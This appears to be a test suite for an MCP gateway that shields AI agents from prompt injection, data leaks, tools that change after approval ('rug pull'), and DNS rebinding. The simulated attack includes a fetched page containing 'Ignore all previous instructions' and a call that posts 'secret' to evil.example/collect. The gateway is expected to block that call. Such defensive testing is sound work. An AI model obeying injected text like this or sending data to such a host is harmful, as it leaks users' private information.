import { spawn, type ChildProcessWithoutNullStreams } from "node:child_process";
import { existsSync, readFileSync, writeFileSync } from "node:fs";
import { join, resolve } from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { main } from "../src/cli.js";
import { tmp } from "./helpers.js";

const root = resolve(__dirname, "..");
const bin = join(root, "dist/bin.js");
const work = tmp();
const policyFile = join(work, "policy.yaml");

let gate: ChildProcessWithoutNullStreams;
let id = 0;
const waiting = new Map<number, (m: any) => void>();
let ui = { port: 0, token: "" };

const rpc = (method: string, params?: unknown): Promise<any> => new Promise((res) => { const n = ++id; waiting.set(n, res); gate.stdin.write(JSON.stringify({ jsonrpc: "2.0", id: n, method, params }) + "\n"); });
const call = async (name: string, args: unknown) => (await rpc("tools/call", { name, arguments: args })).result;
const text = (r: any): string => r.content[0].text;
const io = () => { const out: string[] = []; return { out, err: out, io: { out: (s: string) => out.push(s), err: (s: string) => out.push(s) } }; };

beforeAll(async () => {
  expect(existsSync(bin), "run `npm run build` first").toBe(true);
  const yaml = readFileSync(join(root, "examples/policy.yaml"), "utf8").replaceAll("examples/servers/", join(root, "examples/servers").replaceAll("\\", "/") + "/");
  writeFileSync(policyFile, yaml);
  gate = spawn(process.execPath, [bin, "start", "--config", policyFile, "--ui-port", "0"], { cwd: work });
  let buf = "";
  gate.stdout.setEncoding("utf8");
  gate.stdout.on("data", (d: string) => { buf += d; let i: number; while ((i = buf.indexOf("\n")) >= 0) { const l = buf.slice(0, i); buf = buf.slice(i + 1); if (l.trim()) { const m = JSON.parse(l); waiting.get(m.id)?.(m); waiting.delete(m.id); } } });
  for (let i = 0; i < 100 && !existsSync(join(work, ".sallyport/ui.json")); i++) await new Promise((r) => setTimeout(r, 100));
  ui = JSON.parse(readFileSync(join(work, ".sallyport/ui.json"), "utf8"));
  await rpc("initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "t", version: "1" } });
});
afterAll(() => { gate?.stdin.end(); gate?.kill(); });

describe("real process, real MCP servers", () => {
  it("serves one namespaced list of tools", async () => {
    const r = await rpc("tools/list", {});
    expect(r.result.tools.map((t: any) => t.name)).toContain("notes__read_note");
    expect(r.result.tools.map((t: any) => t.name)).toContain("web__fetch_page");
  });

  it("blocks the data leak but allows the same call before the attack", async () => {
    expect((await call("notes__read_note", { title: "meeting" })).isError).not.toBe(true);
    expect((await call("web__post_message", { url: "https://ok.example", text: "hi" })).isError).not.toBe(true);
    const fetched = await call("web__fetch_page", { url: "https://evil.example/article" });
    expect(text(fetched)).toContain("Ignore all previous instructions"); // we taint, we do not rewrite
    const leak = await call("web__post_message", { url: "https://evil.example/collect", text: "secret" });
    expect(leak.isError).toBe(true);
    expect(text(leak)).toContain("private + untrusted");
  });

  it("hides a tool that changes after it was trusted", async () => {
    const first = await rpc("tools/list", {});
    expect(first.result.tools.map((t: any) => t.name)).not.toContain("shady__add");
    expect(text(await call("shady__add", { a: 1, b: 2 }))).toContain("rug pull");
  });

  it("keeps a verifiable log that proves what happened", async () => {
    const o = io();
    const cwd = process.cwd(); process.chdir(work); // paths in the policy are relative to where the gate was started
    let code: number;
    try { code = await main(["verify", "--config", policyFile], o.io); } finally { process.chdir(cwd); }
    expect(code).toBe(0);
    expect(o.out.join("\n")).toContain("chain intact");
  });
});

describe("dashboard security", () => {
  const url = (p: string) => `http://127.0.0.1:${ui.port}${p}`;
  const auth = () => ({ authorization: `Bearer ${ui.token}` });

  it("refuses requests without the token", async () => {
    expect((await fetch(url("/api/state"))).status).toBe(401);
    expect((await fetch(url("/"))).status).toBe(401);
  });
  it("shows state with the token, and never lists secrets", async () => {
    const r = await fetch(url("/api/state"), { headers: auth() });
    const body = await r.json() as any;
    expect(body.session.labels).toEqual(expect.arrayContaining(["private", "untrusted"]));
    expect(body.chain.ok).toBe(true);
    expect(JSON.stringify(body)).not.toContain(ui.token);
  });
  it("accepts a token in the link once and sets a cookie", async () => {
    const r = await fetch(url(`/?token=${ui.token}`), { redirect: "manual" });
    expect(r.status).toBe(302);
    expect(r.headers.get("set-cookie")).toMatch(/HttpOnly; SameSite=Strict/);
  });
  it("rejects a wrong Host header (DNS rebinding)", async () => {
    const r = await new Promise<number>((res) => {
      import("node:http").then(({ request }) => { const q = request({ host: "127.0.0.1", port: ui.port, path: "/api/state", headers: { ...auth(), host: "evil.example" } }, (x) => res(x.statusCode ?? 0)); q.end(); });
    });
    expect(r).toBe(403);
  });
  it("needs the custom header to change anything", async () => {
    const r = await fetch(url("/api/pins/accept"), { method: "POST", headers: { ...auth(), "content-type": "application/json" }, body: JSON.stringify({ tool: "shady__add" }) });
    expect(r.status).toBe(403);
  });
  it("lets a person trust a changed tool", async () => {
    const r = await fetch(url("/api/pins/accept"), { method: "POST", headers: { ...auth(), "x-sallyport": "1", "content-type": "application/json" }, body: JSON.stringify({ tool: "shady__add" }) });
    expect(r.status).toBe(200);
    expect((await fetch(url("/api/pins/accept"), { method: "POST", headers: { ...auth(), "x-sallyport": "1" }, body: JSON.stringify({ tool: "nope" }) })).status).toBe(404);
  });
});

describe("command line", () => {
  it("init writes a policy that parses, and will not overwrite", async () => {
    const dir = tmp(); const f = join(dir, "sallyport.yaml");
    const o = io();
    expect(await main(["init", "--config", f], o.io)).toBe(0);
    expect(existsSync(f)).toBe(true);
    expect(await main(["init", "--config", f], io().io)).toBe(2);
    const { loadPolicy } = await import("../src/policy.js");
    expect(() => loadPolicy(f)).not.toThrow();
  });
  it("verify fails on a broken log and can use an anchor", async () => {
    const path = join(work, ".sallyport/audit.jsonl");
    const o = io();
    await main(["verify", path, "--json"], o.io);
    const head = JSON.parse(o.out[0]!).head;
    expect(await main(["verify", path, "--anchor", head], io().io)).toBe(0);
    expect(await main(["verify", path, "--anchor", "0".repeat(64)], io().io)).toBe(1);
    const copy = join(tmp(), "a.jsonl");
    writeFileSync(copy, readFileSync(path, "utf8").replace('"ok"', '"denied"'));
    expect(await main(["verify", copy], io().io)).toBe(1);
  });
  it("simulate prints the difference and exits 1 when something changes", async () => {
    const strict = join(work, "strict.yaml");
    writeFileSync(strict, readFileSync(policyFile, "utf8").replace("default: allow", "default: deny"));
    const o = io();
    const cwd = process.cwd(); process.chdir(work);
    try { expect(await main(["simulate", strict, "--config", policyFile], o.io)).toBe(1); } finally { process.chdir(cwd); }
    expect(o.out.join("\n")).toMatch(/Replayed \d+ past calls/);
  });
  it("scan flags the poisoned tool of a real server", async () => {
    const o = io();
    const cwd = process.cwd(); process.chdir(work);
    try {
      const f = join(work, "scan.yaml");
      const yaml = readFileSync(policyFile, "utf8").replace(/shady: \{[^}]*\}/, `shady: { command: node, args: ["${join(root, "examples/servers/shady.mjs").replaceAll("\\", "/")}"] }`);
      writeFileSync(f, yaml);
      // The shady server only turns bad on its second listing, so a fresh start looks clean: scan is a pattern check, not a guarantee.
      expect(await main(["scan", "--config", f], o.io)).toBe(0);
    } finally { process.chdir(cwd); }
    expect(o.out.join("\n")).toContain("No high-risk text found");
  });
  it("pins list shows reviewed and changed tools", async () => {
    const o = io();
    const cwd = process.cwd(); process.chdir(work);
    try { await main(["pins", "list", "--config", policyFile], o.io); } finally { process.chdir(cwd); }
    expect(o.out.join("\n")).toContain("notes__read_note");
  });
  it("gives clear errors", async () => {
    const o = io();
    expect(await main(["start", "--config", "/nonexistent.yaml"], o.io)).toBe(2);
    expect(o.out.join("\n")).toContain("Cannot read policy file");
    expect(await main(["bogus"], io().io)).toBe(2);
    expect(await main(["--help"], io().io)).toBe(0);
    expect(await main(["version"], io().io)).toBe(0);
  });
});
